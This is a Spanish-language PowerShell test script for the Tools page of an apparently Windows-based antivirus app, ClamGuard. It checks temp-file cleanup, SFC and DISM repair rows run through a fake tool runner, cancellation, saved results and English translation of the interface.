    $script:tpAnswer = $tpNo
    $script:tpAsks.Clear()
    $onClick.Invoke($tp.CleanButton, @([EventArgs]::Empty))
    Check 'Herramientas: Limpiar pregunta y con No no borra' ($script:tpAsks.Count -eq 1 -and (-not $tp.ActionRunning) -and -not $tp.ToolRunning -and (Test-Path (Join-Path $tpWt 'a.tmp')) -and (Test-Path (Join-Path $tpUc 'd.bin')) -and $script:tpRun.Count -eq 0) "preguntas=$($script:tpAsks.Count)"

    # Sin categorias marcadas: avisa y no pregunta.
    foreach ($it in $tp.CleanupList.Items) { $it.Checked = $false }
    $script:tpAsks.Clear()
    Check 'Herramientas: sin nada marcado no se puede limpiar' (-not $tp.CleanButton.Enabled)
    foreach ($it in $tp.CleanupList.Items) { $it.Checked = ($it.Tag.Kind -ne $CKt::RecycleBin) }

    # Con otra operacion en curso: Limpiar desactivado y aviso; Analizar sigue.
    $tp.SetAppBusy($true)
    Check 'Herramientas: con AppBusy Limpiar esta desactivado y se ve el aviso' ((-not $tp.CleanButton.Enabled) -and $tp.BusyNoticeShown -and $tp.AnalyzeButton.Enabled)
    $script:tpAsks.Clear()
    $onClick.Invoke($tp.CleanButton, @([EventArgs]::Empty))
    Check 'Herramientas: con AppBusy no se limpia' ($script:tpAsks.Count -eq 0 -and -not $tp.ActionRunning -and (Test-Path (Join-Path $tpWt 'a.tmp')))
    $tp.SetAppBusy($false)
    Check 'Herramientas: al terminar la operacion se puede limpiar' ($tp.CleanButton.Enabled -and -not $tp.BusyNoticeShown)

    # Limpiar con Si: RunAction, cancelable, y resultado guardado.
    $script:tpAnswer = $tpYes
    $script:tpAsks.Clear()
    Set-UiContext
    $onClick.Invoke($tp.CleanButton, @([EventArgs]::Empty))
    $tpCleaning = $tp.ActionRunning -and $tp.IsCleaning -and $tp.ToolRunning -and $tp.CanCancelAction -and -not $tp.BlocksExit -and -not $tp.SafeToRestart -and -not $tp.CleanButton.Enabled -and -not $tp.AnalyzeButton.Enabled -and (Test-OwnVisible $tp.CancelButton) -and $tp.CancelButton.Enabled -and $tp.Summary.Pill.Text -eq ('Trabajando' + $tpWorking)
    Check 'Herramientas: Limpiar usa RunAction y se puede cancelar' ($script:tpAsks.Count -eq 1 -and $tpCleaning) "accion=$($tp.ActionRunning) limpiando=$($tp.IsCleaning) cancelable=$($tp.CanCancelAction)"
    Wait-ToolsIdle $tp
    Check 'Herramientas: Limpiar borra lo marcado y respeta la papelera' (-not (Test-Path (Join-Path $tpWt 'a.tmp')) -and -not (Test-Path (Join-Path $tpWt 'b.tmp')) -and -not (Test-Path (Join-Path $tpUt 'c.tmp')) -and -not (Test-Path (Join-Path $tpUc 'd.bin')) -and -not (Test-Path (Join-Path $tpEr 'e.wer')) -and [CgFakeCleanup]::BinEmptied -eq 0)
    Check 'Herramientas: la limpieza libera la aplicacion al terminar' ($script:tpRun.Count -eq 2 -and $script:tpRun[0] -and -not $script:tpRun[1] -and -not $tp.ActionRunning) ($script:tpRun -join ',')
    $tpFreed = [ClamGuard.ClamAv]::FormatBytes(3900)
    Check 'Herramientas: el resultado dice lo liberado' ($tp.CleanupResult.Contains((Es 'Se liberaron ') + $tpFreed)) "resultado=$($tp.CleanupResult)"
    $tpWhen = [DateTime]::MinValue; $tpBytes = [long]0
    $tpSaved = [ClamGuard.ToolResultStore]::TryGetCleanup([ref]$tpWhen, [ref]$tpBytes)
    Check 'Herramientas: ToolResultStore guarda los bytes liberados' ($tpSaved -and $tpBytes -eq 3900 -and ([DateTime]::UtcNow - $tpWhen).TotalMinutes -lt 5) "$tpSaved $tpBytes $tpWhen"
    Check 'Herramientas: el resumen muestra la ultima limpieza' ($tp.Summary.Detail.Contains(([string][char]0xDA) + 'ltima limpieza: ') -and $tp.Summary.Detail.Contains($tpFreed) -and $tp.Summary.Pill.Text -eq 'Listo') "detalle=$($tp.Summary.Detail)"
    $rowWt = Get-TpRow $tp $CKt::WindowsTemp
    Check 'Herramientas: tras limpiar se vuelve a analizar' ($tp.CleanupList.Items.Count -eq 6 -and $rowWt -ne $null -and $rowWt.SubItems[3].Text -eq [ClamGuard.ClamAv]::FormatBytes(0) -and $tpRunner.Calls -eq 0)

    # Un resultado con archivos en uso lo dice.
    $tpSum = New-Object ClamGuard.CleanupSummary
    $tpSum.BytesFreed = 2048; $tpSum.FilesSkipped = 3
    $tpMsg = [ClamGuard.ToolsPage]::CleanupResultText($tpSum)
    Check 'Herramientas: el resultado cuenta los archivos en uso' ($tpMsg -eq ((Es 'Se liberaron ') + [ClamGuard.ClamAv]::FormatBytes(2048) + '. 3 archivos estaban en uso y se saltaron.')) $tpMsg

    # Fecha de la ultima limpieza en palabras.
    $tpNow = Get-Date -Year 2026 -Month 12 -Day 9 -Hour 12 -Minute 0 -Second 0
    $tpF0 = [ClamGuard.ToolsPage]::FriendlyDate($tpNow.AddHours(-1).ToUniversalTime(), $tpNow)
    $tpF1 = [ClamGuard.ToolsPage]::FriendlyDate($tpNow.AddDays(-1).ToUniversalTime(), $tpNow)
    $tpF3 = [ClamGuard.ToolsPage]::FriendlyDate($tpNow.AddDays(-3).ToUniversalTime(), $tpNow)
    $tpF9 = [ClamGuard.ToolsPage]::FriendlyDate($tpNow.AddDays(-9).ToUniversalTime(), $tpNow)
    Check 'Herramientas: fecha de la ultima limpieza en palabras' ($tpF0.StartsWith('hoy a las ') -and $tpF1.StartsWith('ayer a las ') -and $tpF3 -eq (Es 'hace 3 d{i}as') -and $tpF9 -eq $tpNow.AddDays(-9).ToString('dd/MM/yyyy', [Globalization.CultureInfo]::InvariantCulture)) "$tpF0 | $tpF1 | $tpF3 | $tpF9"

    # CancelAction detiene el analisis.
    Set-UiContext
    $onClick.Invoke($tp.AnalyzeButton, @([EventArgs]::Empty))
    $tpCancelled = $tp.IsAnalyzing -and $tp.CancelAction()
    Wait-ToolsIdle $tp
    Check 'Herramientas: CancelAction detiene el analisis' ($tpCancelled -and -not $tp.ToolRunning -and $tp.CleanupStatus.Contains('cancelado') -and $tp.AnalyzeButton.Enabled) "estado=$($tp.CleanupStatus)"

    $tpForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $tpForm.PerformLayout()
    $tpCards = @(Get-Descendants $tp | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $tpOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $tpCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$tpOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Herramientas: nada se sale de su tarjeta al 150 %' ($tpCards.Count -ge 1 -and $tpOverflow.Count -eq 0) ("tarjetas=$($tpCards.Count) " + (($tpOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Herramientas: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($tpForm -ne $null) { $tpForm.Dispose() }
    Remove-Item -Recurse -Force $tpBase -ErrorAction SilentlyContinue
}

# Barrido en ingles: ningun texto visible en espanol.
$tpEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $tpEnForm = New-Object System.Windows.Forms.Form
    $tpEnForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $tpEnRoots = New-CgRoots
    $tpEn = New-Object ClamGuard.ToolsPage -ArgumentList (New-Object CgFakeToolRunner), ([CgFakeCleanup]::Factory($tpEnRoots))
    $tpEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $tpEnForm.Controls.Add($tpEn)
    foreach ($c in (Get-Descendants $tpEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($tpEnForm)
    $tpEn.OnPageShown()
    $tpTexts = New-Object System.Collections.ArrayList
    function Add-TpTexts($page) {
        foreach ($c in (Get-Descendants $page)) {
            if ($c -is [System.Windows.Forms.TextBoxBase]) { continue }
            [void]$tpTexts.Add([string]$c.Text)
            if ($c -is [System.Windows.Forms.ListView]) {
                [void]$tpTexts.Add($c.EmptyText)
                foreach ($col in $c.Columns) { [void]$tpTexts.Add($col.Text) }
                foreach ($it in $c.Items) { foreach ($si in $it.SubItems) { [void]$tpTexts.Add($si.Text) } }
            }
        }
        # La cabecera de la ventana traduce el titulo como en las demas paginas.
        [void]$tpTexts.Add([ClamGuard.L10n]::Tr($page.Title)); [void]$tpTexts.Add($page.Subtitle); [void]$tpTexts.Add($page.Summary.Detail)
        [void]$tpTexts.Add($page.Summary.Pill.Text); [void]$tpTexts.Add($page.CleanupStatus); [void]$tpTexts.Add($page.CleanupResult)
    }
    Add-TpTexts $tpEn
    $tpEn.SetAppBusy($true)
    Add-TpTexts $tpEn
    $tpEn.SetAppBusy($false)
    $tpEnCats = New-Object 'System.Collections.Generic.List[ClamGuard.CleanupCategory]'
    foreach ($k in [Enum]::GetValues([ClamGuard.CleanupKind])) {
        $cat = New-Object ClamGuard.CleanupCategory
        $cat.Kind = $k; $cat.Title = [ClamGuard.CleanupEngine]::TitleFor($k); $cat.Bytes = 1024 * 1024; $cat.Files = 3
        $tpEnCats.Add($cat)
    }
    $tpEn.ShowCategories($tpEnCats)
    Add-TpTexts $tpEn
    $tpEnSum = New-Object ClamGuard.CleanupSummary
    $tpEnSum.BytesFreed = 2048; $tpEnSum.FilesSkipped = 1; $tpEnSum.RootsSkipped = 1
    [void]$tpTexts.Add([ClamGuard.ToolsPage]::CleanupResultText($tpEnSum))
    $tpEnSum.FilesSkipped = 4; $tpEnSum.Canceled = $true
    [void]$tpTexts.Add([ClamGuard.ToolsPage]::CleanupResultText($tpEnSum))
    [ClamGuard.ToolResultStore]::SaveCleanup([DateTime]::UtcNow, 5000)
    $tpEn.OnPageShown()
    [void]$tpTexts.Add($tpEn.Summary.Detail)
    $tpSpanish = @('Archivos', 'Listo', 'Herramientas', 'Analizar', 'Cancelar', 'Miniaturas')
    $tpUntranslated = New-Object System.Collections.ArrayList
    foreach ($t in $tpTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $tpSpanish -contains $t -or $t.Contains('liberad') -or $t.Contains('limpieza') -or $t.Contains('archivos') -or $t.Contains('Temporales') -or $t.Contains('Papelera')) { [void]$tpUntranslated.Add($t) }
    }
    Check 'Herramientas: todo traducido al ingles' ($tpUntranslated.Count -eq 0 -and $tpTexts.Count -gt 30) ("textos=$($tpTexts.Count) sin traducir: " + (($tpUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'Herramientas: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($tpEnForm -ne $null) { $tpEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
    Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
}


Section 'Interfaz: Herramientas, reparacion de Windows'
function Wait-TpUntil([scriptblock]$cond) {
    $w = [Diagnostics.Stopwatch]::StartNew()
    while (-not (& $cond) -and $w.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 10 }
    return (& $cond)
}
$rpForm = $null
$rpGate = $null
Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
try {
    $TPk = [ClamGuard.ToolParsers]
    # Un resultado de DISM guardado de ayer: la fila lo muestra al abrir la pagina.
    [ClamGuard.ToolResultStore]::Save('dism', [DateTime]::UtcNow.AddDays(-1), $TPk::DismOk)
    $rpRunner = New-Object CgFakeToolRunner
    $rpForm = New-Object System.Windows.Forms.Form
    $rpForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $rp = New-Object ClamGuard.ToolsPage -ArgumentList $rpRunner, ([CgFakeCleanup]::Factory((New-CgRoots)))
    $rp.Dock = [System.Windows.Forms.DockStyle]::Fill
    $rpForm.Controls.Add($rp)
    # La pagina recibe las lineas de progreso con BeginInvoke: necesita su ventana.
    $null = $rp.Handle
    foreach ($c in (Get-Descendants $rp)) { $null = $c.Handle }
    $rp.Ask = $tpAsk
    $script:rpReports = New-Object System.Collections.ArrayList
    $rp.ShowReport = [Action[string, string]]{ param($t, $x) [void]$script:rpReports.Add(@($t, $x)) }
    $rp.OnPageShown()
    $rpCats = New-Object 'System.Collections.Generic.List[ClamGuard.CleanupCategory]'
    $rpCat = New-Object ClamGuard.CleanupCategory
    $rpCat.Kind = [ClamGuard.CleanupKind]::WindowsTemp; $rpCat.Title = 'Temporales de Windows'; $rpCat.Bytes = 1000; $rpCat.Files = 1
    $rpCats.Add($rpCat)
    $rp.ShowCategories($rpCats)
    $sfc = $rp.Sfc; $dism = $rp.Dism
    $rpCards = @(Get-Descendants $rp | Where-Object { $_ -is [ClamGuard.SectionCard] } | ForEach-Object { $_.Title })
    Check 'Reparacion: tarjeta con SFC (Comprobar) y DISM (Reparar)' (($rpCards -contains (Es 'Reparaci{o}n de Windows')) -and $sfc.Button.Text -eq 'Comprobar' -and $dism.Button.Text -eq 'Reparar' -and $sfc.Title -eq 'Comprobar archivos del sistema' -and $dism.Title -eq 'Reparar la imagen de Windows' -and $sfc.Button.Enabled -and $dism.Button.Enabled -and -not (Test-OwnVisible $sfc.CancelButton) -and -not (Test-OwnVisible $dism.CancelButton) -and $rp.CleanButton.Enabled) ($rpCards -join ',')
    Check 'Reparacion: ultimo resultado guardado o sin ejecutar' ($sfc.LastText.Contains((Es 'A{u}n no se ha ejecutado')) -and $dism.LastText.Contains($TPk::DismOk) -and $dism.LastText.Contains('ayer a las') -and $sfc.ResultText -eq '' -and -not (Test-OwnVisible $sfc.DetailsLink)) "sfc=$($sfc.LastText) dism=$($dism.LastText)"

    # SFC con progreso: se detiene a mitad (42 %) hasta abrir la puerta.
    $rpGate = New-Object System.Threading.ManualResetEvent $false
    $rpRunner.Gate = $rpGate
    $rpRunner.Lines = @('Beginning system scan.  This process will take some time.', 'Verification 5% complete.', 'Verification 42% complete.')
    $rpRunner.LinesAfter = @('Verification 87% complete.', 'Verification 100% complete.')
    $rpRunner.Output = "Verification 100% complete.`r`nWindows Resource Protection did not find any integrity violations."
    $rpRunner.ExitCode = 0
    $rpRunner.Started = $false
    Set-UiContext
    $onClick.Invoke($sfc.Button, @([EventArgs]::Empty))
    $rpMid = Wait-TpUntil { $sfc.Percent -eq 42 }
    Check 'Reparacion: SFC muestra el porcentaje que lee de su salida' ($rpMid -and $sfc.Running -and $sfc.StatusText.Contains('42 %') -and (Test-OwnVisible $sfc.Bar) -and -not $sfc.Bar.IsIndeterminate) "pct=$($sfc.Percent) estado=$($sfc.StatusText)"
    Check 'Reparacion: SFC se ejecuta con sfc.exe /scannow en UTF-16' ($rpRunner.LastExe -eq 'sfc.exe' -and $rpRunner.LastArguments -eq '/scannow' -and $rpRunner.LastEncoding -eq [System.Text.Encoding]::Unicode -and $rpRunner.LastTimeout -ge 3600000) "$($rpRunner.LastExe) $($rpRunner.LastArguments) $($rpRunner.LastTimeout)"
    Check 'Reparacion: con SFC en marcha DISM, Analizar y Limpiar estan desactivados' ($rp.ToolRunning -and -not $dism.Button.Enabled -and -not $sfc.Button.Enabled -and -not $rp.CleanButton.Enabled -and -not $rp.AnalyzeButton.Enabled -and (Test-OwnVisible $sfc.CancelButton) -and $sfc.CancelButton.Enabled -and -not (Test-OwnVisible $dism.CancelButton) -and -not (Test-OwnVisible $rp.CancelButton))
    Check 'Reparacion: SFC no ocupa la aplicacion y se puede cancelar' ((-not $rp.ActionRunning) -and $rp.CanCancelAction -and -not $rp.BlocksExit -and -not $rp.SafeToRestart -and $rp.Summary.Pill.Text -eq ('Trabajando' + $tpWorking)) "pill=$($rp.Summary.Pill.Text)"
    [void]$rpGate.Set()
    Wait-ToolsIdle $rp
    $rpWhen = [DateTime]::MinValue; $rpSaved = $null
    $rpOk = [ClamGuard.ToolResultStore]::TryGet('sfc', [ref]$rpWhen, [ref]$rpSaved)
    Check 'Reparacion: la barra llega a 100 y el resumen es el del interprete' ((-not $sfc.Running) -and $sfc.Percent -eq 100 -and $sfc.ResultText -eq $TPk::SfcOk -and $sfc.HintText -eq '' -and (Test-OwnVisible $sfc.DetailsLink) -and -not (Test-OwnVisible $sfc.Bar)) "pct=$($sfc.Percent) res=$($sfc.ResultText)"
    Check 'Reparacion: el resultado de SFC se guarda' ($rpOk -and $rpSaved -eq $TPk::SfcOk -and ([DateTime]::UtcNow - $rpWhen).TotalMinutes -lt 5) "$rpOk $rpSaved"
    Check 'Reparacion: al terminar todo vuelve a estar disponible' ($dism.Button.Enabled -and $sfc.Button.Enabled -and $rp.CleanButton.Enabled -and -not $rp.ToolRunning -and -not $rp.CanCancelAction -and $rp.SafeToRestart -and $rp.Summary.Pill.Text -eq 'Listo' -and -not (Test-OwnVisible $sfc.CancelButton))
    $onLinkClicked.Invoke($sfc.DetailsLink, [object[]]@([System.Windows.Forms.LinkLabelLinkClickedEventArgs]::new($sfc.DetailsLink.Links[0])))
    Check 'Reparacion: Ver detalles muestra la salida completa' ($script:rpReports.Count -eq 1 -and $script:rpReports[0][1].Contains('did not find any integrity violations') -and $sfc.DetailsLink.Text -eq 'Ver detalles') "informes=$($script:rpReports.Count)"

    # SFC que no puede reparar: sugiere DISM. Reparacion pendiente: su propio texto, sin sugerencia.
    $rpRunner.Gate = $null
    $rpRunner.Lines = @('Verification 100% complete.'); $rpRunner.LinesAfter = @()
    $rpRunner.Output = 'Windows Resource Protection found corrupt files but was unable to fix some of them.'
    Set-UiContext
    $onClick.Invoke($sfc.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $rp
    Check 'Reparacion: SFC sin reparar sugiere Reparar la imagen de Windows' ($sfc.ResultText -eq $TPk::SfcNotFixed -and $sfc.HintText.Contains('Reparar la imagen de Windows') -and (Test-OwnVisible $sfc.HintLabel)) "pista=$($sfc.HintText)"
    $rpRunner.Output = 'There is a system repair pending which requires reboot to complete.'
    Set-UiContext
    $onClick.Invoke($sfc.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $rp
    Check 'Reparacion: reparacion pendiente muestra su propio resumen' ($sfc.ResultText -eq $TPk::SummaryRepairPending -and $sfc.HintText -eq '' -and -not (Test-OwnVisible $sfc.HintLabel)) "res=$($sfc.ResultText)"

    # DISM: argumentos exactos y Cancelar.
    $rpGate.Reset()
    $rpRunner.Gate = $rpGate
    $rpRunner.Lines = @('[==========                 18.0%                          ]')
    $rpRunner.LinesAfter = @('[==========================100.0%==========================]')
    $rpRunner.Output = 'The restore operation completed successfully.'
    $rpRunner.Started = $false
    Set-UiContext
    $onClick.Invoke($dism.Button, @([EventArgs]::Empty))
    $rpMid = Wait-TpUntil { $dism.Percent -eq 18 }
    Check 'Reparacion: DISM con /Online /Cleanup-Image /RestoreHealth y OEM' ($rpMid -and $rpRunner.LastExe -eq 'DISM.exe' -and $rpRunner.LastArguments -eq '/Online /Cleanup-Image /RestoreHealth' -and $rpRunner.LastEncoding.CodePage -eq [ClamGuard.RealToolRunner]::OemEncoding().CodePage) "$($rpRunner.LastExe) $($rpRunner.LastArguments)"
    Check 'Reparacion: con DISM en marcha SFC esta desactivado' ($dism.Running -and -not $sfc.Button.Enabled -and -not $rp.CleanButton.Enabled -and (Test-OwnVisible $dism.CancelButton) -and -not (Test-OwnVisible $sfc.CancelButton))
    $onClick.Invoke($dism.CancelButton, @([EventArgs]::Empty))
    Wait-ToolsIdle $rp
    $rpOk = [ClamGuard.ToolResultStore]::TryGet('dism', [ref]$rpWhen, [ref]$rpSaved)
    Check 'Reparacion: Cancelar llama al token y la fila muestra Cancelado' ($rpRunner.SawCancel -and -not $dism.Running -and $dism.ResultText -eq $TPk::SummaryCanceled -and $dism.Button.Enabled -and $sfc.Button.Enabled) "res=$($dism.ResultText)"
    Check 'Reparacion: una cancelacion no sustituye el ultimo resultado guardado' ($rpOk -and $rpSaved -eq $TPk::DismOk) "$rpSaved"

    # CancelAction (Escape, Salir) cancela la herramienta en curso.
    $rpGate.Reset()
    $rpRunner.Lines = @('Verification 10% complete.'); $rpRunner.LinesAfter = @()
    Set-UiContext
    $onClick.Invoke($sfc.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $sfc.Percent -eq 10 })
    $rpCancel = $rp.CancelAction()
    $rpCanceling = $sfc.StatusText
    Wait-ToolsIdle $rp
    Check 'Reparacion: CancelAction cancela SFC' ($rpCancel -and $rpRunner.SawCancel -and $sfc.ResultText -eq $TPk::SummaryCanceled -and -not $rp.ToolRunning -and $rpCanceling -eq ('Cancelando' + $tpWorking)) "estado=$rpCanceling res=$($sfc.ResultText)"

    # DISM correcto: la barra llega a 100.
    $rpRunner.Gate = $null
    $rpRunner.Lines = @('[==========                 18.0%                          ]', '[==========================100.0%==========================]')
    Set-UiContext
    $onClick.Invoke($dism.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $rp
    Check 'Reparacion: DISM correcto llega a 100 con su resumen' ($dism.Percent -eq 100 -and $dism.ResultText -eq $TPk::DismOk) "pct=$($dism.Percent) res=$($dism.ResultText)"

    $rpForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $rpForm.PerformLayout()
    $rpOverflow = New-Object System.Collections.ArrayList
    foreach ($card in @(Get-Descendants $rp | Where-Object { $_ -is [ClamGuard.SectionCard] })) { foreach ($o in (Get-CardOverflow $card)) { [void]$rpOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Reparacion: nada se sale de su tarjeta al 150 %' ($rpOverflow.Count -eq 0) ((($rpOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Reparacion: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($rpGate -ne $null) { [void]$rpGate.Set() }
    if ($rpForm -ne $null) { $rpForm.Dispose() }
    Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
}

# Reparacion en ingles: ningun texto visible en espanol.
$rpEnForm = $null
$rpEnGate = $null
try {
    [ClamGuard.L10n]::Load('en')
    [ClamGuard.ToolResultStore]::Save('sfc', [DateTime]::UtcNow, [ClamGuard.ToolParsers]::SfcFixed)
    $rpEnRunner = New-Object CgFakeToolRunner
    $rpEnForm = New-Object System.Windows.Forms.Form
    $rpEnForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $rpEn = New-Object ClamGuard.ToolsPage -ArgumentList $rpEnRunner, ([CgFakeCleanup]::Factory((New-CgRoots)))
    $rpEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $rpEnForm.Controls.Add($rpEn)
    $null = $rpEn.Handle
    foreach ($c in (Get-Descendants $rpEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($rpEnForm)
    $rpEn.ShowReport = [Action[string, string]]{ param($t, $x) }
    $rpEn.OnPageShown()
    $rpTexts = New-Object System.Collections.ArrayList
    function Add-RpTexts($page) {
        foreach ($c in (Get-Descendants $page)) {
            if ($c -is [System.Windows.Forms.TextBoxBase] -or $c -is [System.Windows.Forms.ListView]) { continue }
            [void]$rpTexts.Add([string]$c.Text)
        }
        foreach ($t in @($page.Sfc, $page.Dism)) { [void]$rpTexts.Add($t.Title); [void]$rpTexts.Add($t.LastText); [void]$rpTexts.Add($t.StatusText); [void]$rpTexts.Add($t.ResultText); [void]$rpTexts.Add($t.HintText) }
        [void]$rpTexts.Add($page.Summary.Pill.Text)
    }
    Add-RpTexts $rpEn
    $rpEnGate = New-Object System.Threading.ManualResetEvent $false
    $rpEnRunner.Gate = $rpEnGate
    $rpEnRunner.Lines = @('Verification 42% complete.')
    Set-UiContext
    $onClick.Invoke($rpEn.Sfc.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $rpEn.Sfc.Percent -eq 42 })
    Add-RpTexts $rpEn
    [void]$rpEnGate.Set()
    $rpEnRunner.Gate = $null
    Wait-ToolsIdle $rpEn
    $rpEnRunner.Output = 'Windows Resource Protection found corrupt files but was unable to fix some of them.'
    Set-UiContext
    $onClick.Invoke($rpEn.Sfc.Button, @([EventArgs]::Empty))
    Wait-ToolsIdle $rpEn
    Add-RpTexts $rpEn
    $rpEnGate.Reset()
    $rpEnRunner.Gate = $rpEnGate
    $rpEnRunner.Lines = @('[===  18.0%  ]')
    Set-UiContext
    $onClick.Invoke($rpEn.Dism.Button, @([EventArgs]::Empty))
    [void](Wait-TpUntil { $rpEn.Dism.Percent -eq 18 })
    Add-RpTexts $rpEn
    [void]$rpEn.CancelAction()
    Add-RpTexts $rpEn
    Wait-ToolsIdle $rpEn
    Add-RpTexts $rpEn
    $rpSpanish = @('Comprobar', 'Reparar', 'Listo', 'Cancelar')
    $rpUntranslated = New-Object System.Collections.ArrayList
    foreach ($t in $rpTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $rpSpanish -contains $t -or $t.Contains('Windows no') -or $t.Contains('imagen') -or $t.Contains('archivos') -or $t.Contains('vez') -or $t.Contains('detalles') -or $t.Contains('Cancelando') -or $t.Contains('cancelada')) { [void]$rpUntranslated.Add($t) }
    }
    Check 'Reparacion: todo traducido al ingles' ($rpUntranslated.Count -eq 0 -and $rpTexts.Count -gt 30 -and $rpEn.Dism.ResultText -eq 'Operation canceled.' -and $rpEn.Sfc.HintText.Length -gt 0) ("textos=$($rpTexts.Count) sin traducir: " + (($rpUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'Reparacion: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($rpEnGate -ne $null) { [void]$rpEnGate.Set() }
    if ($rpEnForm -ne $null) { $rpEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
    Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
}

# Salir de ClamGuard o pulsar Escape con SFC en marcha.
$rxMf = $null
$rxGate = $null
try {
    $rxRunner = New-Object CgFakeToolRunner
    $rxGate = New-Object System.Threading.ManualResetEvent $false
    $rxRunner.Gate = $rxGate
    $rxRunner.Lines = @('Verification 10% complete.')
    $rxMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $rxMf.Pages.Register('tools', [Func[ClamGuard.PageBase]]{ New-Object ClamGuard.ToolsPage -ArgumentList $rxRunner, ([CgFakeCleanup]::Factory((New-CgRoots))) })
    $null = $rxMf.NavigateTo('tools', $true)
    $rxTp = $rxMf.Pages.Current
    $null = $rxMf.Handle; $null = $rxTp.Handle
    $mfType.GetField('_trayHintShown', $npi).SetValue($rxMf, $true)
    $script:rxMsgs = New-Object System.Collections.ArrayList
    $script:rxAnswer = [System.Windows.Forms.DialogResult]::No
    $rxMf.Ask = [Func[string, string, System.Windows.Forms.MessageBoxButtons, System.Windows.Forms.MessageBoxIcon, System.Windows.Forms.DialogResult]]{ param($t, $c, $b, $i) [void]$script:rxMsgs.Add([string]$t); $script:rxAnswer }
    $script:rxPageMsgs = New-Object System.Collections.ArrayList
    $script:rxPageAnswer = [System.Windows.Forms.DialogResult]::No
    $rxTp.Ask = [Func[string, string, System.Windows.Forms.MessageBoxButtons, System.Windows.Forms.MessageBoxIcon, System.Windows.Forms.DialogResult]]{ param($t, $c, $b, $i) [void]$script:rxPageMsgs.Add([string]$t); $script:rxPageAnswer }
    $rxClosing = $mfType.GetMethod('OnFormClosing', $npi, $null, [Type[]]@([object], [System.Windows.Forms.FormClosingEventArgs]), $null)
    $rxAllow = $mfType.GetField('_allowClose', $npi)
    function Invoke-RxClosing { $ev = [System.Windows.Forms.FormClosingEventArgs]::new([System.Windows.Forms.CloseReason]::UserClosing, $false); $null = $rxClosing.Invoke($rxMf, [object[]]@($rxMf, $ev)); return $ev }
    function Start-RxSfc { $rxGate.Reset(); $onClick.Invoke($rxTp.Sfc.Button, @([EventArgs]::Empty)); return (Wait-TpUntil { $rxTp.Sfc.Percent -eq 10 }) }
    $rxEsc = $mfType.GetMethod('OnKeyDown', $npi)
    $rxMf.ResidentRunningCheck = [Func[bool]]{ $false }

    $rxStarted = Start-RxSfc
    Check 'Salir con SFC: SFC no ocupa la aplicacion pero su trabajo se puede cancelar' ($rxStarted -and $rxMf.PageWorkCancellable() -and -not $rxMf.PageWorkBlocksExit() -and -not [bool]$mfType.GetField('_busy', $npi).GetValue($rxMf))

    # Cerrar sin residente, respuesta No: pregunta y no cancela.
    $script:rxMsgs.Clear(); $script:rxAnswer = [System.Windows.Forms.DialogResult]::No
    $ev = Invoke-RxClosing
    Check 'Salir con SFC: cerrar sin residente pregunta y con No sigue' ($ev.Cancel -and $script:rxMsgs.Count -eq 1 -and $script:rxMsgs[0].Contains('se cancelar') -and $rxTp.Sfc.Running -and -not $rxRunner.SawCancel) "mensajes=$($script:rxMsgs -join ' | ')"

    # Escape: la pagina pregunta (No por defecto) antes de cancelar SFC.
    $script:rxPageMsgs.Clear(); $script:rxPageAnswer = [System.Windows.Forms.DialogResult]::No
    $rxEsc.Invoke($rxMf, [object[]]@([System.Windows.Forms.KeyEventArgs]::new([System.Windows.Forms.Keys]::Escape)))
    Check 'Salir con SFC: Escape pregunta y con No no cancela' ($script:rxPageMsgs.Count -eq 1 -and $script:rxPageMsgs[0].Contains('Comprobar archivos del sistema') -and $rxTp.Sfc.Running -and $rxTp.Sfc.CancelButton.Enabled) "preguntas=$($script:rxPageMsgs -join ' | ')"

    # Con el residente activo: cerrar oculta la ventana sin preguntar y SFC sigue.
    $rxMf.ResidentRunningCheck = [Func[bool]]{ $true }
    $rxMf.Show()
    $script:rxMsgs.Clear()
    $ev = Invoke-RxClosing
    $rxVisible = $rxMf.Visible
    Check 'Salir con SFC: con el residente activo cerrar oculta y SFC sigue' ($ev.Cancel -and -not $rxVisible -and $script:rxMsgs.Count -eq 0 -and $rxTp.Sfc.Running -and -not $rxRunner.SawCancel -and -not [bool]$rxAllow.GetValue($rxMf)) "visible=$rxVisible mensajes=$($script:rxMsgs.Count)"
